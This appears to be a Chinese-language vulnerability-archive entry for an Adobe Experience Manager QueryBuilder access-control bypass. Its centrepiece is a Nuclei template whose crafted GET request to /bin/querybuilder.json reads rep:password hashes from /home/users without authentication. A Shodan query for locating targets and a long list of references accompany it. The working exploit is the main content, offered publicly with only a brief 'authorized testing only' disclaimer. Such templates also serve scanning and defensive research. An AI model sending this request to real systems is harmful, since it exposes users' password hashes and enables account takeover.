---
title: 'aem-querybuilder-bypass: AEM QueryBuilder JSON Exposure - Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AEM QueryBuilder
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-querybuilder-bypass.yaml
biupoc_url: https://poc.biu.life/ti/-vhzi-5vm_Lo3lE1cUZS-qJAtO_W0pJujkDWaihQTgKhTwG0ViNAs8d11hUJvvCWQueOtl-oGn7Y4ALt8Ib9fMmA36fBO-5NrKWXzPxG
references:
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-27832
- https://www.tenable.com/plugins/was/115061
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
- https://s4e.io/tools/aem-querybuilder-json-exposure-bypass-scanner
- https://adapt.to/2019/presentations/adaptto2019-securing-aem-webapps-by-hacking-them-mikhail-egorov.pdf
- https://rootxravi.medium.com/unveiling-my-journey-the-discovery-of-my-first-aem-related-bug-de680bd45efd
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-querybuilder-json-servlet.yaml
- https://www.pentestpartners.com/security-blog/quick-wins-with-adobe-experience-manager/
- https://beaglesecurity.com/blog/vulnerability/aem-querybuilder-internal-path-read.html
- https://infosecwriteups.com/how-i-found-my-first-aem-related-bug-5ea901aad3f4
- https://speakerdeck.com/0ang3el/hunting-for-security-bugs-in-aem-webapps
- https://dayzerosec.com/vulns/2021/09/20/how-i-found-my-first-adobe-experience-manager-related-bug.html
- https://waseem29-portfolio.pages.dev/blog/aem
- https://www.tenable.com/plugins/was/115057
- https://github.com/assetnote/hopgoblin
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.2
---

# aem-querybuilder-bypass: AEM QueryBuilder JSON Exposure - Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-vhzi-5vm_Lo3lE1cUZS-qJAtO_W0pJujkDWaihQTgKhTwG0ViNAs8d11hUJvvCWQueOtl-oGn7Y4ALt8Ib9fMmA36fBO-5NrKWXzPxG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AEM QueryBuilder
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adobe Experience Manager QueryBuilder endpoint allows unauthenticated attackers to extract sensitive user repository data, including password hashes from the rep:password field in /home/users. This vulnerability bypasses access controls and exposes bcrypt/SHA-256 password hashes through the querybuilder.json API, enabling potential credential compromise and account takeover attacks.

## PoC

```yaml
id: aem-querybuilder-bypass

info:
  name: AEM QueryBuilder JSON Exposure - Bypass
  author: tess,assetnote
  severity: critical
  description: |
    Adobe Experience Manager QueryBuilder endpoint allows unauthenticated attackers to extract sensitive user repository data, including password hashes from the rep:password field in /home/users. This vulnerability bypasses access controls and exposes bcrypt/SHA-256 password hashes through the querybuilder.json API, enabling potential credential compromise and account takeover attacks.
  reference:
    - https://experienceleague.adobe.com/docs/experience-manager-65/developing/platform/query-builder/querybuilder-api.html
    - https://slcyber.io/assetnote-security-research-center/finding-critical-bugs-in-adobe-experience-manager/
    - https://github.com/assetnote/hopgoblin
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.component:"Adobe Experience Manager"
  tags: aem,adobe,exposure,querybuilder,vuln

http:
  - raw:
      - |
        GET /bin/querybuilder.json;x='x/graphql/execute/json/x'?path=%2Fhome%2Fusers&type=rep%3AUser&p.hits=selective&p.properties=rep%3Apassword&p.limit=3 HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"rep:password"'
          - '"success":true'
          - '"results":'
          - '"hits":'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: password_count
        group: 1
        part: body
        regex:
          - '"results":(\d+)'
        internal: true

      - type: dsl
        dsl:
          - '"Found password: " + password_count'
# digest: 4a0a00473045022057b2f8bf703ff036ff4414f25eb2b5f21dc31fc77658c540fd375aef72426b6d022100f50f46f33386429facfcac873e2f99a9b56de8bab9de04aeb787be75622ba22f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-querybuilder-bypass-aem-querybuilder-json-exposure-bypass.yaml`](../../pocs/2025/2025_aem-querybuilder-bypass-aem-querybuilder-json-exposure-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-querybuilder-bypass.yaml
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-27832
- https://www.tenable.com/plugins/was/115061
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
- https://s4e.io/tools/aem-querybuilder-json-exposure-bypass-scanner
- https://adapt.to/2019/presentations/adaptto2019-securing-aem-webapps-by-hacking-them-mikhail-egorov.pdf
- https://rootxravi.medium.com/unveiling-my-journey-the-discovery-of-my-first-aem-related-bug-de680bd45efd
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-querybuilder-json-servlet.yaml
- https://www.pentestpartners.com/security-blog/quick-wins-with-adobe-experience-manager/
- https://beaglesecurity.com/blog/vulnerability/aem-querybuilder-internal-path-read.html
- https://infosecwriteups.com/how-i-found-my-first-aem-related-bug-5ea901aad3f4
- https://speakerdeck.com/0ang3el/hunting-for-security-bugs-in-aem-webapps
- https://dayzerosec.com/vulns/2021/09/20/how-i-found-my-first-adobe-experience-manager-related-bug.html
- https://waseem29-portfolio.pages.dev/blog/aem
- https://www.tenable.com/plugins/was/115057
- https://github.com/assetnote/hopgoblin
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.2
